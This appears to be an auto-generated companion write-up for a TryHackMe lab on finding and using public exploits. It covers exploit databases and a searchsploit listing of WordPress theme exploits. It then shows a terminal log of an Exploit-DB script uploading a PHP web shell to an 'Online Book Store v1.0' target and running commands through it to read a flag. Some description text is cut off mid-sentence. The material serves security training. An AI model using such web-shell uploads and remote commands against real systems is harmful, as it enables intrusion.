# Exploit Vulnerabilities

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3F728C395F98317D`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Exploit Vulnerabilities.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Exploit%20Vulnerabilities.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

In this room, we are going to be going over some means of identifying vulnerabilities and coupling our research skills to learn how these can be abused. Additionally, you will find some publicly available resources that are essential additions to your skill set and tools when performing vulnerability research and exploitation. You will then get to apply all of this into a practical challenge at the end of the room.

## Concept

There is a myriad of tools and services available in cybersecurity for vulnerability scanning. Ranging from being commercial (and footing a heavy bill) to open-source and free, vulnerability scanners are convenient means of quickly canvassing an application for flaws. For example, the vulnerability scanner Nessus has both a free (community) edition and commercial. The commercial version costing thousands of pounds for a year's license will likely be used in organisations providing penetration testing services or audits. If you’d like to know more about Nessus, check out the TryHackMe room dedicated to it. I have detailed some of the advantages and disadvantages of using a vulnerability scann

## Objective

Reproduce the documented solution for Exploit Vulnerabilities and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Finding Manual Exploits
- Practical: Manual Exploitation

## Tools

python, file

## Phases

### exploitation: Finding Manual Exploits

Rapid7 Much like other services such as Exploit DB and NVE, Rapid7 is a vulnerability research database. The only difference being that this database also acts as an exploit database. Using this service, you can filter by type of vulnerability (I.e. application and operating system). Additionally, the database contains instructions for exploiting applications using the popular Metasploit tool (you will learn about this tool in-depth later in the learning path). For example, this entry on Rapid7

Documented artifact:
searchsploit wordpress
WordPress Theme Think Responsive 1.0 - Arbitr | php/webapps/29332.txt
WordPress Theme This Way - 'upload_settings_i | php/webapps/38820.php
WordPress Theme Toolbox - 'mls' SQL Injection | php/webapps/38077.txt
WordPress Theme Trending 0.1 - 'cpage' Cross- | php/webapps/36195.txt
WordPress Theme Uncode 1.3.1 - Arbitrary File | php/webapps/39895.php
WordPress Theme Urban City - 'download.php' A | php/webapps/39296.txt
WordPress Theme Web Minimalist 1.1 - 'index.p | php/webapps/36184.txt
WordPress Theme White-Label Framework 2.0.6 - | php/webapps/38105.txt
WordPress Theme Wp-ImageZoom - 'id' SQL Injec | php/webapps/38063.txt
WordPress Theme Zoner Real Estate - 4.1.1 Per | php/webapps/47436.txt

### exploitation: Practical: Manual Exploitation

Find out the version of the application that is running. What are the name and version number of the application? (This can all be found on the first page of the vulnerable application) *Online Book Store v1.0* Now use the resources and skills from this module to find an exploit that will allow you to gain remote access to the vulnerable machine. No answer needed* (https://www.exploit-db.com/exploits/47887) Use this exploit against the vulnerable machine. What is the value of the flag located in

Documented artifact:
┌──(kali㉿kali)-[~/Downloads]
└─$ python3 47887.py http://{target_ip}
> Attempting to upload PHP web shell...
> Verifying shell upload...
> Web shell uploaded to http://{target_ip}/bootstrap/img/DMXP3aW7rw.php
> Example command usage: http://{target_ip}/bootstrap/img/DMXP3aW7rw.php?cmd=whoami
> Do you wish to launch a shell here? (y/n): y
RCE $ ls
DMXP3aW7rw.php
OyWjgNLIbq.php
android_studio.jpg
beauty_js.jpg
c_14_quick.jpg
c_sharp_6.jpg
doing_good.jpg
flag.txt
img1.jpg
img2.jpg
img3.jpg
kotlin_250x250.png
logic_program.jpg
mobile_app.jpg
pro_asp4.jpg
pro_js.jpg
unnamed.png
web_app_dev.jpg

RCE $ pwd
/var/www/html/bootstrap/img

RCE $ cat flag.txt
<REDACTED_FLAG>

RCE $ exit

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Exploit Vulnerabilities.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Exploit%20Vulnerabilities.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
